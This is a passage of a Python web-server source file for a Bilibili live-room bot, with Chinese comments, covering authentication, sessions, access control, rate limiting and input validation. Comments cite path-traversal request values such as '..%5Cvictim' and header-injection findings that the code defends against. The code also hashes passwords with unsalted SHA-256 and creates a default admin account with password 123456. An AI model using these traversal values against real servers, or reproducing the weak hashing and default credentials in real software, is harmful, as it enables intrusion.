    **日期不合法必须是 400**，不能是 500：那是用户传错了参数，不是服务器坏了。
    以前各端点的 `except Exception` 一律 `status_code=500` —— 于是即便
    `tzutil.BadDateError` 有全局处理器，也永远走不到（异常先被这里接住了），
    用户看到的是 500 + 一句「日期 'abc' 不合法」。实测模糊测试里
    `/api/room/{id}/guards` 等 3 个接口就是这么红的。
    """
    if isinstance(exc, tzutil.BadDateError):
        return JSONResponse({"error": str(exc), "hint": "bad_date"}, status_code=400)
    return JSONResponse({"error": _err_text(exc, prefix)}, status_code=500)


def _err_text(exc: BaseException, prefix: str = "") -> str:
    """各接口 `except` 里拼错误文案的统一入口。

    以前每个端点都写 `{"error": f"读取日期列表失败：{exc}"}` —— 库坏掉时用户
    看到的是「读取日期列表失败：file is not a database」，一行英文，
    既不知道严重程度，也不知道该动哪个文件。凡是数据库错误一律走
    `_db_error_hint`（它会说明「库损坏了 / 怎么办」），其余保持原前缀。
    """
    if isinstance(exc, sqlite3.DatabaseError):
        return _db_error_hint(exc)
    return f"{prefix}{exc}" if prefix else str(exc)



# ══════════════════════════════════════════════════════════════════
#  Auth
# ══════════════════════════════════════════════════════════════════

_SESSIONS: dict[str, tuple[float, str, str, list]] = {}  # token -> (expiry, username, role, allowed_rooms)
# `_RATE_LIMIT` 在下面「限流」那一段定义（带分桶说明）。这里**不要**再贴一份：
# 同名赋值会把前面那次静默覆盖掉，读代码的人改了这一份会发现「怎么改都没效果」。
_AUTH_CONFIG_PATH: str = "data/users.json"


def _hash_password(password: str) -> str:
    return hashlib.sha256(password.encode("utf-8")).hexdigest()


def _migrate_old_users(old_file: Path, users: dict) -> dict:
    """Migrate plain-text passwords and old format to new format."""
    try:
        old = json.loads(old_file.read_text(encoding="utf-8"))
    except Exception:
        return users
    for uname, info in old.items():
        if uname in users:
            continue
        pw = info.get("password", "")
        role = info.get("role", "user")
        allowed_rooms = info.get("rooms", info.get("allowed_rooms", []))
        if role == "streamer":
            role = "user"
        users[uname] = {
            "password_hash": _hash_password(pw) if pw else "",
            "role": role,
            "allowed_rooms": allowed_rooms,
        }
    old_file.rename(old_file.with_suffix(".json.bak"))
    return users


#: users.json 存在但解析失败时置 True —— 用来阻止「静默重建默认账号」。
_USERS_CORRUPT = False


class _UsersSnapshot(dict):
    """`_load_users()` 的返回值。记住「读到的是什么」，让 `_save_users` 能做三方合并。

    **为什么需要**：所有调用方都是「读 → 改一两个键 → 写」的形态。如果两次
    这样的操作并发（冻结 exe 里托盘线程重置管理员密码 + WebUI 循环线程保存用户），
    后写的那次会把先写的那次**整份覆盖掉** —— 用户看到「改密码没生效」或
    「刚建的账号没了」。实测 8 线程各加一个用户，最后只剩 1 个。
    """

    snapshot: dict | None = None


def _load_users() -> dict:
    """加载用户配置. 返回 {username: {password_hash, role, allowed_rooms}}

    **解析失败不能当成「没有用户」**：以前这里 `except: pass` → 返回 {}，
    紧接着 `_init_users()` 会认为「全新安装」并把默认账号 `ayabot/123456`
    （管理员）写回去 —— 也就是一次文件损坏会静默恢复一个弱口令后门，
    同时把用户自己设的密码/主播账号全部抹掉。现在损坏时备份原文件、
    打错误日志、并置 `_USERS_CORRUPT` 阻止重建默认账号。
    """
    global _USERS_CORRUPT
    p = _base() / _AUTH_CONFIG_PATH
    if p.exists():
        try:
            data = json.loads(p.read_text(encoding="utf-8"))
            if isinstance(data, dict):
                return _with_snapshot(data)
            raise ValueError(f"users.json 顶层不是对象（{type(data).__name__}）")
        except Exception as exc:
            _USERS_CORRUPT = True
            try:
                backup = p.with_name(p.name + ".corrupt-" + time.strftime("%Y%m%d%H%M%S"))
                backup.write_bytes(p.read_bytes())
                logger.error(
                    "users.json 解析失败（%s），已备份到 %s；"
                    "为避免静默恢复默认弱口令账号，本次**不会**重建默认账号。"
                    "请人工检查该文件。", exc, backup)
            except Exception:
                logger.error("users.json 解析失败（%s），且备份失败；不重建默认账号。", exc)
            return {}
    # Migrate old auth/users.json if present
    old_p = _base() / "auth" / "users.json"
    if old_p.exists():
        return _with_snapshot(_migrate_old_users(old_p, {}))
    return _with_snapshot({})


#: users.json 的读-改-写必须串行。RLock：`_save_users` 内部可能再走一次 `_load_users`。
_USERS_LOCK = threading.RLock()


def _with_snapshot(data: dict) -> "_UsersSnapshot":
    snap = _UsersSnapshot(data)
    snap.snapshot = copy.deepcopy(dict(data))
    return snap


def _merge_users(base: dict, mine: dict, disk: dict) -> dict:
    """三方合并：只把「我改过的键」应用到磁盘上的最新内容。

    `base` = 我读到的快照，`mine` = 我改完想写的，`disk` = 现在磁盘上的。
    别人在这期间改的其它账号不会被冲掉；我改的那个账号以我为准。
    我删掉的账号（在 base 有、mine 没有）才真的删。
    """
    merged = dict(disk)
    for name, info in mine.items():
        if name not in base or base.get(name) != info:
            merged[name] = info
    for name in base:
        if name not in mine:
            merged.pop(name, None)
    return merged


def _save_users(users: dict) -> None:
    with _USERS_LOCK:
        _save_users_locked(users)


def _save_users_locked(users: dict) -> None:
    p = _base() / _AUTH_CONFIG_PATH
    p.parent.mkdir(parents=True, exist_ok=True)
    snapshot = getattr(users, "snapshot", None)
    if isinstance(snapshot, dict) and not _USERS_CORRUPT:
        # 三方合并：调用方中间可能熬过了好几个 await，磁盘上的内容已经不是
        # 他读到的那份了。直接整份覆盖 = 别人刚做的修改静默丢失。
        # 磁盘读不出来（空表 = 损坏或刚被清空）时**不合并**：宁可整份写，
        # 也不能因为「读不到」把调用方手里的其它账号当成「已删除」。
        disk = _load_users()
        if disk:
            users = _merge_users(snapshot, dict(users), dict(disk))
    # Strip plain-text passwords for safety, keep only password_hash
    clean = {}
    for uname, info in users.items():
        entry = {
            "password_hash": info.get("password_hash", _hash_password(info.get("password", ""))),
            "role": info.get("role", "user"),
            "allowed_rooms": info.get("allowed_rooms", info.get("rooms", [])),
        }
        if info.get("must_reset_password"):
            entry["must_reset_password"] = True
        clean[uname] = entry
    # 原子写：这个文件被截断 = 所有账号丢失，而 _init_users 会把默认
    # ayabot/123456 管理员写回去（等于静默降级成弱口令）。
    atomic_write_text(p, json.dumps(clean, ensure_ascii=False, indent=2), backup=True)
    # 立刻让实时权限缓存失效：`_live_users()` 靠 mtime+size 判失效，而 Windows 上
    # 同一毫秒内两次写入的 mtime 可能相同；我们自己写的路径就直接清掉，不用赌精度。
    try:
        _USERS_LIVE_CACHE.update({"mtime": -1.0, "size": -1})
    except Exception:  # noqa: BLE001
        pass


def _init_users() -> None:
    """初始化 users.json：**只在全新安装时**创建默认账号。

    以前这里每次启动都执行 `if "ayabot" not in users: users["ayabot"] = {默认 123456}` ——
    用户在「用户管理」里把那个默认弱口令账号删掉，重启后它就**原封不动地回来了**
    （还带 `must_reset_password`），等于「删了也没用」，而且永远留着一个 123456 的
    管理员后门。同理 config.yaml 里的默认账号也会被反复塞回来。

    现在：只有 users.json **不存在或为空**（= 全新安装 / 全部账号被删光）才建默认账号，
    并且打一条 WARNING 说明「正在重建默认账号」。已有任何账号就不动它。
    """
    users = _load_users()
    if _USERS_CORRUPT:
        # 文件坏了就别往里写：写了等于用默认弱口令账号覆盖掉用户的账号表。
        logger.error("跳过默认账号初始化（users.json 损坏，见上一条错误日志）")
        return
    if users:
        # 已有账号表：只做一件无害的事 —— 给仍是默认密码的 ayabot 补 must_reset 标记
        default_pw_hash = _hash_password("123456")
        ayabot = users.get("ayabot")
        if isinstance(ayabot, dict) and ayabot.get("password_hash") == default_pw_hash \
                and "must_reset_password" not in ayabot:
            ayabot["must_reset_password"] = True
            _save_users(users)
        return

    logger.warning(
        "users.json 不存在或为空，正在创建默认管理员账号（用户名 %r，密码 123456）。"
        "登录后请立刻到「用户管理」修改密码。", AUTH_USER or "ayabot")
    default_pw_hash = _hash_password("123456")
    # `must_reset_password` 只在**密码就是默认 123456**时置位。
    # 以前这里对任何账号都置 True，于是用户自己在 config.yaml 里设的
    # web_ui.username/password 一登录就被要求改密码（预览站/自检也卡在这一步，
    # 表现为「登录后一直不出现房间列表」）。
    weak = (not AUTH_PASS) or AUTH_PASS == "123456"
    users[AUTH_USER or "ayabot"] = {
        "password_hash": _hash_password(AUTH_PASS) if AUTH_PASS else default_pw_hash,
        "role": "admin",
        "allowed_rooms": [],
        "must_reset_password": weak,
    }
    if "ayabot" not in users:
        users["ayabot"] = {"password_hash": default_pw_hash, "role": "admin",
                           "allowed_rooms": [], "must_reset_password": True}
    _save_users(users)


#: 上次给这个 session 续发 Cookie 的时间（避免每个请求都 Set-Cookie）。
#: 服务端过期时间做滑动，浏览器里的 Cookie 也必须跟着滑动，
#: 否则「服务端还认、浏览器已经删了」→ 用户 60 分钟一到照样被踢。
_SESSION_COOKIE_AT: dict[str, float] = {}

#: 浏览器 Cookie 最多每这么久续发一次（滑动窗口的一半左右）。
_COOKIE_REFRESH_EVERY = 600.0


def _touch_session(token: str) -> bool:
    """把会话的到期时间往后推（滑动过期）。返回是否真的做了续期。

    以前到期时间是**登录时算死的**：用户连续操作满 `session_timeout`（默认 1 小时）
    会被突然判 401 → 前端跳回登录页，正在编辑的表单全丢。
    这是常驻管理工具，活跃使用就该一直有效。
    """
    sess = _SESSIONS.get(token)
    if not sess:
        return False
    now = time.time()
    if sess[0] <= now:
        return False
    new_exp = now + _SESSION_TIMEOUT
    # 只在过半时才真正延长，避免每个请求都写字典（也是 Set-Cookie 的节流依据）
    if new_exp - sess[0] < _SESSION_TIMEOUT / 2:
        return False
    _SESSIONS[token] = (new_exp, sess[1], sess[2], sess[3])
    return True


#: users.json 的实时缓存（mtime + size 双判据）。
#: ACL 每个请求都要知道「你现在是什么角色、能看哪些房间」，但真读盘太贵。
#: 命中缓存时只做一次 `stat()`（十几微秒），文件一变就重新读。
_USERS_LIVE_CACHE: dict[str, Any] = {"mtime": -1.0, "size": -1, "data": {}}

#: 上次因「users.json 读不到」而告警的时间（避免每请求刷日志）。
_USERS_BLIND_WARNED_AT = 0.0


def _live_users() -> dict | None:
    """读 users.json（按 mtime+size 缓存）。权限判定必须走这个，不能信 session 快照。

    返回 `None` 表示「**现在读不到**」（文件正被替换、权限问题、内容损坏），
    和「读到了、里面就是没有这个账号」是两件完全不同的事：

      - 读到了但没有该账号 → 账号被删/改名，会话必须立刻作废；
      - 读不到 → 不能把所有人踢下线。一次瞬时读失败（`os.replace` 的窗口期、
        杀毒软件锁文件）会让**全部**已登录设备跳回登录页，而用户重新登录
        同样要读这个文件 —— 等于把可恢复的抖动放大成全员锁死。
        这时沿用 session 里的快照（下一个请求若是真的删了账号，照样会命中）。
    """
    p = _base() / _AUTH_CONFIG_PATH
    try:
        st = p.stat()
    except OSError:
        return None
    if _USERS_LIVE_CACHE["mtime"] == st.st_mtime and _USERS_LIVE_CACHE["size"] == st.st_size:
        data = _USERS_LIVE_CACHE["data"]
        return data if isinstance(data, dict) else None
    data = _load_users()
    if _USERS_CORRUPT:
        return None
    _USERS_LIVE_CACHE.update({"mtime": st.st_mtime, "size": st.st_size, "data": data})
    return data


def _grant_session(token: str, username: str, role: str = "user",
                   allowed_rooms: list | None = None, *,
                   ensure_user: bool = True, ttl: float | None = None) -> None:
    """建一个登录会话；`ensure_user=True` 时顺带把账号写进 users.json。

    **为什么必须走这个入口**：权限（role / allowed_rooms）现在是**实时**从
    users.json 读的 —— 不能信 session 里的快照，否则管理员撤销授权后，
    对方只要一直有请求在跑（每次活跃都会续期）就永远保有权限。实测修之前：
    撤销房间授权后旧会话仍能读该房间（200）、admin 降级成 user 后仍能读明文密钥（200）。

    副作用是「只写 `_SESSIONS` 不建账号」的会话会被当成「账号已删除」而立刻作废。
    自检脚本和第三方集成需要造会话，就统一走这里。

    注意：账号**已存在**时不覆盖它的 role/allowed_rooms —— users.json 是唯一
    事实来源，调用方想造「被降级」的场景应该直接改 users.json。

    `ttl` 覆写到几点过期（秒，可为负）。**只给自检用** —— 用来造「已过期」或
    「还剩 5 分钟」的会话；生产代码一律用默认的 `_SESSION_TIMEOUT`。
    """
    username = str(username)
    if ensure_user:
        users = _load_users()
        if username not in users:
            users[username] = {
                # 随机密码：这个账号只是「让会话有归属」，不是给人登录用的
                "password_hash": _hash_password(secrets.token_hex(16)),
                "role": role,
                "allowed_rooms": list(allowed_rooms or []),
            }
            _save_users(users)
    expiry = time.time() + (_SESSION_TIMEOUT if ttl is None else float(ttl))
    _SESSIONS[token] = (expiry, username, str(role), list(allowed_rooms or []))


def _user_role(token: str) -> tuple[str, str, list]:
    """返回 (username, role, allowed_rooms) 或 ("", "", [])。

    **role / allowed_rooms 必须实时从 users.json 读，不能信 session 里的快照。**
    session 里存的是登录那一刻的 `(expiry, username, role, allowed_rooms)`，而
    `_touch_session` 会在每次活跃请求续期 —— 只要用户一直在用，会话永不自然过期，
    于是管理员改的权限**永远不生效**。实测（真 uvicorn）：

        撤销主播的房间授权 → 旧会话仍能读该房间的排行/导出、甚至改配置（200）
        把管理员降级成 user → 旧会话仍能读 `/api/general_config` 的明文密钥（200）
        直接删掉账号         → 旧会话仍然有效（`/api/me` 200）

    现在 session 只负责「你是谁」（username），「你能做什么」每次实时查表。
    `_live_users()` 按 mtime+size 缓存，只是在文件变化时才真读盘。
    """
    sess = _SESSIONS.get(token)
    if not sess or sess[0] <= time.time():
        return ("", "", [])
    username = sess[1]
    users = _live_users()
    if users is None:
        # 读不到 users.json：沿用登录时的快照，避免一次瞬时读失败把所有人踢下线。
        # 只在第一次（或隔了足够久）告警一次，别每个请求刷一行。
        global _USERS_BLIND_WARNED_AT
        now = time.time()
        if now - _USERS_BLIND_WARNED_AT > 300:
            _USERS_BLIND_WARNED_AT = now
            logger.warning(
                "users.json 暂时读不到，权限判定沿用会话快照（可用性优先）；"
                "若持续出现请检查该文件是否损坏或被其它程序占用")
        rooms_snap = sess[3] if isinstance(sess[3], list) else []
        return (username, str(sess[2] or "user"), rooms_snap)
    info = users.get(username)
    if not isinstance(info, dict):
        # 账号被删除/改名 → 这个会话必须立刻作废，而不是等它自然过期
        _SESSIONS.pop(token, None)
        _SESSION_COOKIE_AT.pop(token, None)
        logger.info("会话作废：账号 %r 已不存在（token 尾号 %s）", username, token[-6:])
        return ("", "", [])
    rooms = info.get("allowed_rooms", info.get("rooms", []))
    return (username, str(info.get("role", "user")), rooms if isinstance(rooms, list) else [])


def _drop_other_sessions(username: str, keep: str = "") -> int:
    """踢掉某个用户除 `keep` 之外的其它会话，返回踢掉的个数。

    改密码/删账号时必须调：否则「用旧密码登录的设备」在会话到期前依然完全可用 ——
    用户以为改密码就把别人赶出去了，实际没有。`keep` 是当前请求的 token，
    留着它才不会刚改完密码就被弹回登录页。
    """
    victims = [t for t, v in list(_SESSIONS.items())
               if v and v[1] == username and t != keep]
    for t in victims:
        _SESSIONS.pop(t, None)
        _SESSION_COOKIE_AT.pop(t, None)
    return len(victims)


def _check_auth(request: Request) -> bool:
    token = request.cookies.get("session")
    if token and token in _SESSIONS:
        sess = _SESSIONS[token]
        if sess[0] > time.time():
            _touch_session(token)      # 活跃即续期（滑动过期）
            return True
        else:
            _SESSIONS.pop(token, None)
            _SESSION_COOKIE_AT.pop(token, None)
    return False


#: 免登录但**自身校验 token** 的只读外部查询接口。
#: 增删这里要非常小心：曾经 `/api/external/` 整个前缀都在免登录名单里，
#: 导致重置/清空 API 密钥的 POST 也无需任何凭证。
_PUBLIC_EXTERNAL_GETS: frozenset[str] = frozenset({
    "/api/external/ranking",
    "/api/external/user_stats",
    "/api/external/room_stats",
    "/api/external/api_token",   # 只返回掩码状态，给插件探测用
})

#: 只有管理员能读的接口：响应里含**明文**密钥。
_SECRET_PATHS: frozenset[str] = frozenset({
    "/api/general_config",
    "/api/llm_config",
    "/api/llm_config/export",
    "/api/templates",
    "/api/bili_accounts",
})

#: 只给管理员的路径前缀（含子路径）。
#: `GET /api/bili_accounts` 会把**全站**的 B站账号（uid/昵称/关联房间）列出来，
#: 以前任何登录用户都能读 —— 主播账号能枚举别人的账号和房间号。
#: 界面上「用户管理 → B站账号」本来也只有管理员能进，所以收紧不影响任何人。
_ADMIN_ONLY_PREFIXES: tuple[str, ...] = ("/api/bili_accounts",)

#: 允许 `/api/proxy_image` 代理的域名后缀（B站图片 CDN）。
_ALLOWED_IMAGE_SUFFIXES: tuple[str, ...] = (
    ".hdslb.com", ".hdslb.org", ".bilibili.com", ".bilivideo.com", ".biliimg.com",
)
#: 单张图片上限：足够覆盖礼物图标/头像，又不会被拿来当文件下载器
_MAX_PROXY_IMAGE_BYTES = 5 * 1024 * 1024
#: `/api/proxy_image` 最多跟随几次重定向（每跳都要重新过白名单）
_MAX_IMAGE_REDIRECTS = 3
#: 放进响应头之前必须剔掉的控制字符（header 注入防御）
_CTRL_CHARS = re.compile(r"[\x00-\x1f\x7f]")


#: 放进 `Content-Disposition` 的文件名片段只允许这些字符。
#: 值可能来自 query（`dates=` 的多选原文、`date_from`），而 **Starlette 不校验
#: header 里的 CRLF** —— 实测 `raw_headers` 里原样保留，挡不挡全看下游
#: http 解析器。不能赌，直接白名单。
_FILENAME_SAFE = re.compile(r"[^0-9A-Za-z._-]+")


def _safe_filename_part(value: object, limit: int = 40) -> str:
    """把一段外部输入变成可以放进响应头的文件名字片段。

    `2026-01-01` → 原样；带引号/换行的 → 全部换成下划线。
    """
    text = _FILENAME_SAFE.sub("_", str(value or "")).strip("._")
    return text[:limit]

#: `/api/rooms/{id}` 或 `/api/rooms/{id}/xxx`
_ROOM_PATH_RE = re.compile(r"^/api/rooms/([^/]+)(/.*)?$")

#: 弹幕 XML 导入（唯一允许超过 8MB 的请求体）。
#: **必须用正则匹配真实路由**：这里以前写的是 `path.endswith("/danmaku/import")`，
#: 而真实路由是 `/api/rooms/{id}/import/danmaku-xml` —— 后缀永远对不上，
#: 于是导入接口拿到的是全局 8MB 上限，而不是 XML 模块自己的 64MB。
#: 实测：声明 20MB / 50MB 直接 413「Content Too Large」，
#: 而 `danmaku_xml` 里那句「上限 64 MB」的友好提示用户永远看不到。
#: 一场几小时的录播弹幕就是 20–50MB，等于这个功能对大文件根本没生效。
_XML_IMPORT_PATH_RE = re.compile(r"^/api/rooms/[^/]+/import/danmaku-xml$")

#: `/api/bili_accounts/{uid}` 或 `/api/bili_accounts/{uid}/xxx`
_ACCOUNT_PATH_RE = re.compile(r"^/api/bili_accounts/([^/]+)(/.*)?$")

#: 房间号 / B站 UID 的合法形状。
#: **必须白名单**：房间号和 uid 都会被拼进文件路径
#: （`rooms/<id>/`、`accounts/<uid>/`），而 URL 里 `\` 会被解码成反斜杠。
#: 实测 `DELETE /api/rooms/..%5Cvictim` → 200，`rooms/../victim` 整个目录被删；
#: `POST /api/bili_accounts/..%5Cx/nickname` 能在任意目录写 meta.yaml，
#: `DELETE /api/bili_accounts/..%5Cx` 能删任意目录。上面那个 `[^/]+` 放行反斜杠。
_IDENT_RE = re.compile(r"^[0-9A-Za-z_-]{1,32}$")


def _valid_ident(value: str) -> bool:
    return bool(_IDENT_RE.match(value or ""))


def _safe_subdir(base: Path, name: str) -> Optional[Path]:
    """`base/name` 且必须真的在 base 里面；否则返回 None。

    第二道防线（第一道是 `_valid_ident`）：哪怕以后有新的调用点忘了校验，
    也不会因为 `..` / 绝对路径指到目录外面去。
    """
    try:
        if not _valid_ident(name):
            return None
        root = Path(base).resolve()
        target = (root / name).resolve()
        if target == root or root not in target.parents:
            return None
        return target
    except Exception:
        return None

#: 普通账号（role=user）**允许**对自己名下房间做的写操作。
#: 其余一切写操作默认只有管理员能做 —— 这是有意选择「默认拒绝」：
#: 以前是「默认放行 + 少数黑名单」，结果 `/api/rooms/{id}/*` 的 24 个接口
#: （删房间、删历史数据、清弹幕、重写配置、重置 API 密钥）任何登录用户
#: 都能对任意房间调用，只要知道房间号（典型 IDOR）。新加接口也不会再默默敞口。
_USER_ROOM_MUTATIONS: frozenset[str] = frozenset({
    "/start",     # 启自己的机器人
    "/stop",      # 停自己的机器人
    "/restart",   # 重启自己的机器人
    "/config",    # 改自己房间的模板/关键词等配置
})

#: 普通账号允许的非房间写操作：改自己的登录密码、注销自己的会话
_USER_GLOBAL_MUTATIONS: frozenset[str] = frozenset({
    "/api/user/password",
    "/api/logout",
})


#: 全局请求限流：**按用途分桶**。
#:
#: 以前所有非静态路径共用一个「每 IP 每分钟 60 次」的桶 —— 而 exe 模式下
#: **所有请求都来自 127.0.0.1**（同一个人、同一个桶）。实测：
#:   打开房间排行榜 → 前 50 名各一个头像 = 50 次 `/api/proxy_image`
#:   → 再加十几次正常请求 → 第 61 次拿到 429 `{"error":"rate limited"}`
#:   → 用户点「保存」看到一句英文报错，一分钟内什么都干不了。
#:
#: 图片代理有自己的保护（域名白名单、磁盘缓存、飞行中请求合并、并发信号量、
#: 边读边限长、上游 429 重试），不该占用「业务接口」的额度。
#: 给它单独一个宽松的桶：一屏排行榜 50 个头像 + 礼物图标也够用，
#: 但仍然不是无上限。
_RATE_LIMIT: dict[str, list[float]] = {}
_RATE_LIMIT_IMAGE: dict[str, list[float]] = {}
_RATE_WINDOW = 60.0
_RATE_MAX = 60
_RATE_MAX_IMAGE = 240


def _bucket_limited(bucket: dict[str, list[float]], ip: str, cap: int) -> bool:
    """固定窗口限流：`ip` 在 `_RATE_WINDOW` 秒内第 cap+1 次 → True。"""
    now = time.time()
    if ip not in bucket:
        bucket[ip] = []
    keep = [t for t in bucket[ip] if now - t < _RATE_WINDOW]
    bucket[ip] = keep
    if len(keep) >= cap:
        return True
    bucket[ip].append(now)
    return False


def _rate_limited(ip: str) -> bool:
    """**业务接口**的限流（每 IP 每分钟 60 次）。

    签名必须保持「一个位置参数」：十几个自检脚本把它打桩成
    `lambda ip: False`，多一个参数就会让它们全打在 `/api/proxy_image` 上 500
    （实测 `check_all_routes` 就是这么红的）。图片用下面那个独立的函数。
    """
    return _bucket_limited(_RATE_LIMIT, ip, _RATE_MAX)


def _image_rate_limited(ip: str) -> bool:
    """图片代理的独立桶（每 IP 每分钟 240 次）。"""
    return _bucket_limited(_RATE_LIMIT_IMAGE, ip, _RATE_MAX_IMAGE)



#: 单个请求体上限（弹幕 XML 导入路径单独放行到导入模块自己的上限）
_MAX_REQUEST_BYTES = 8 * 1024 * 1024

#: 登录失败记录：`ip:<ip>` / `user:<用户名>` → [失败时间戳]
_LOGIN_FAILS: dict[str, list[float]] = {}
_LOGIN_WINDOW = 300.0        # 5 分钟窗口
_LOGIN_MAX_IP_FAILS = 20     # 同一 IP 窗口内最多 20 次失败
_LOGIN_MAX_USER_FAILS = 12   # 同一用户名窗口内最多 12 次失败（防撞库）
_LOGIN_MAX_BODY = 4096       # 登录请求体上限：真实请求只有几十字节


def _login_key_allowed(key: str, now: float, limit: int) -> bool:
    fails = [t for t in _LOGIN_FAILS.get(key, []) if now - t < _LOGIN_WINDOW]
    _LOGIN_FAILS[key] = fails
    return len(fails) < limit


def _login_limited(ip: str, username: str = "") -> bool:
    """登录专用限速：按 IP 和按用户名各算一份。

    以前 `/api/login` 在中间件里**先于** `_rate_limited` 返回，
    于是唯一一个不需要登录的写接口也是唯一一个完全没有限速的接口 ——
    可以把字典当爆破目标（60 次/分钟只是别的接口的限制，这里一次都没有）。
    两个维度都要限：只限 IP 挡不住换 IP，只限用户名挡不住撞库。
    """
    now = time.time()
    if not _login_key_allowed(f"ip:{ip}", now, _LOGIN_MAX_IP_FAILS):
        return True
    if username and not _login_key_allowed(
            f"user:{username.lower()}", now, _LOGIN_MAX_USER_FAILS):
        return True
    return False


def _login_record_fail(ip: str, username: str) -> None:
    now = time.time()
    for key in (f"ip:{ip}", f"user:{username.lower()}"):
        _LOGIN_FAILS.setdefault(key, []).append(now)


def _login_clear(ip: str, username: str) -> None:
    """登录成功后清掉**这个用户名**的失败计数。

    以前这里把 `ip:{ip}` 也一起 pop 掉。后果是一个**现成的限速绕过**：
    任何一次成功登录都会把这个 IP 的爆破额度清零 —— 攻击者只要手里有
    任意一个能登录的账号（自己的、同事的、还没改过默认密码的），
    每撞 19 次就登录一次重置，20 次/5 分钟的 IP 限速形同虚设。

    所以 IP 维度的失败计数**不清零**，让它按 `_LOGIN_WINDOW`（5 分钟）
    自然过期 —— 正常用户偶尔打错几次密码，过期后照常可用；
    而靠「登录一次重置一次」刷额度这条路就断了。

    `ip` 参数保留（调用方和自检都按两参数调用），只是不再用它做清零。
    """
    _LOGIN_FAILS.pop(f"user:{username.lower()}", None)


def _purge_stale_state() -> dict[str, int]:
    """清掉会话/限流/扫码会话里的过期条目，返回各类清除数量。

    这三个字典都以「外部输入」为键、只增不减：
      - `_RATE_LIMIT`：每个访问过的 IP 留一个条目，空列表也**从不删除**
      - `_SESSIONS`：只有被再次使用的过期 token 才会被 pop；用户登出后
        再也没用过的那批旧 token 一直留着（每个 64 字节 + 用户名/角色）
      - `_BILI_LOGIN_SESSIONS`：打开扫码页但不扫码，QrCodeLogin 对象就永久留着
    机器人是常驻服务，跑几个月这些都会慢慢涨；端口如果被扫描到，
    `_RATE_LIMIT` 会被扫出成百上千个条目。
    """
    now = time.time()
    purged = {"rate_limit_ips": 0, "sessions": 0, "qr_sessions": 0, "login_fails": 0}

    for key in list(_LOGIN_FAILS):
        hits = [t for t in _LOGIN_FAILS.get(key, []) if now - t < _LOGIN_WINDOW]
        if hits:
            _LOGIN_FAILS[key] = hits
        else:
            _LOGIN_FAILS.pop(key, None)
            purged["login_fails"] += 1

    for ip in list(_RATE_LIMIT):
        times = [t for t in _RATE_LIMIT.get(ip, []) if now - t < _RATE_WINDOW]
        if times:
            _RATE_LIMIT[ip] = times
        else:
            _RATE_LIMIT.pop(ip, None)
            purged["rate_limit_ips"] += 1

    # 图片桶也要清，否则「扫一遍图片代理」会在内存里留下同样多的空条目。
    for ip in list(_RATE_LIMIT_IMAGE):
        times = [t for t in _RATE_LIMIT_IMAGE.get(ip, []) if now - t < _RATE_WINDOW]
        if times:
            _RATE_LIMIT_IMAGE[ip] = times
        else:
            _RATE_LIMIT_IMAGE.pop(ip, None)

    for token in list(_SESSIONS):
        entry = _SESSIONS.get(token)
        if not entry or entry[0] <= now:
            _SESSIONS.pop(token, None)
            purged["sessions"] += 1

    # Cookie 续发记录也要跟着清：session 没了它就没有意义，
    # 不清的话「登录-登出」反复几十次会一直涨。
    for token in list(_SESSION_COOKIE_AT):
        if token not in _SESSIONS:
            _SESSION_COOKIE_AT.pop(token, None)

    for sid in list(_BILI_LOGIN_SESSIONS):
        sess = _BILI_LOGIN_SESSIONS.get(sid) or {}
        created = float(sess.get("created_at") or 0)
        # B站 二维码 180s 失效，留 10 分钟足够扫码 + 落盘
        if not created or now - created > 600:
            _BILI_LOGIN_SESSIONS.pop(sid, None)
            purged["qr_sessions"] += 1

    return purged


# ══════════════════════════════════════════════════════════════════
#  Gift icon cache
# ══════════════════════════════════════════════════════════════════

_GIFT_ICON_CACHE: dict[int, str] = {}
_GIFT_NAME_CACHE: dict[str, str] = {}
_GIFT_PRICE_CACHE: dict[str, tuple[int, str]] = {}   # 礼物名 → (单价, 币种)；导入历史数据时用于估算金额
_GIFT_CACHE_BUILT = False
_GIFT_CACHE_RETRY_AT = 0.0          # 构建失败后的重试时间点（0 = 立即可以重试）
_GIFT_CACHE_RETRY_SECONDS = 300     # 失败后 5 分钟再试，别让每个请求都等 8 秒超时
_GIFT_PRICE_PATH = "data/gift_prices.json"           # 相对 _ROOMS_BASE_DIR，缓存一份供离线导入用

#: 源码仓库根目录（`app/web/server.py` → 上两级）。自检模式下用来判定
#: 「这个写操作会不会落到用户真实的部署目录里」。冻结 exe 里指向 _MEIPASS，
#: 与 `%LOCALAPPDATA%\Ayabot` 不同，所以永远不触发该判定（exe 本来也不跑自检）。
_REPO_ROOT = Path(__file__).resolve().parents[2]


def _gift_price_file() -> Path:
    return _base() / _GIFT_PRICE_PATH


def _load_gift_prices_from_disk() -> dict[str, tuple[int, str]]:
    p = _gift_price_file()
    if not p.exists():
        return {}
    try:
        raw = json.loads(p.read_text(encoding="utf-8"))
    except Exception:
        return {}
    out: dict[str, tuple[int, str]] = {}
    for name, val in (raw.get("prices") or {}).items():
        try:
            price, coin = val
            out[str(name)] = (int(price), str(coin))
        except (TypeError, ValueError, OverflowError):
            # OverflowError 不是理论问题：`json.loads` 把 `Infinity` / `1e400`
            # 读成 float('inf')（**这是合法 JSON 输入**，Python 的 json 默认接受），
            # 而 `int(float('inf'))` 抛的是 OverflowError，`(TypeError, ValueError)`
            # 抓不到 → 整个函数抛出去。
            # 它被 `_build_gift_cache()` 和 XML 导入接口调用，后果是：礼物价格表
            # 整个建不起来（导入时所有金额都算成 0），而且那个后台任务每 5 分钟
            # 重建一次、每次都在同一行崩。
            continue
    return out


def _save_gift_prices_to_disk(prices: dict[str, tuple[int, str]]) -> None:
    try:
        p = _gift_price_file()
        # 自检/探针脚本一律不许往仓库里的真实数据目录写。
        #
        # 这里以前只认 `AYABOT_TEST_GUARD == "1"`，而那个变量**默认是关的** ——
        # 于是「直接跑 python scripts/check_xxx.py」这条最常见的排查路径完全没有闸，
        # 实测把用户的 `data/gift_prices.json`（831 条礼物价格）覆盖成了 2 条
        # （后来只能从 B站 重新拉完整目录重建）。
        # `app.testguard` 除了环境变量，还看进程是不是 `check_/probe_/rev_` 脚本。
        from app.testguard import refuse_real_write  # noqa: PLC0415
        if refuse_real_write(p, "写礼物价格缓存"):
            return
        p.parent.mkdir(parents=True, exist_ok=True)
        atomic_write_text(p, json.dumps(
            {"updated_at": int(time.time()),
             "prices": {k: [v[0], v[1]] for k, v in prices.items()}},
            ensure_ascii=False))
    except Exception as exc:  # 缓存写不进去不影响主流程
        logger.warning("save gift prices failed: %s", exc)


async def _build_gift_cache() -> None:
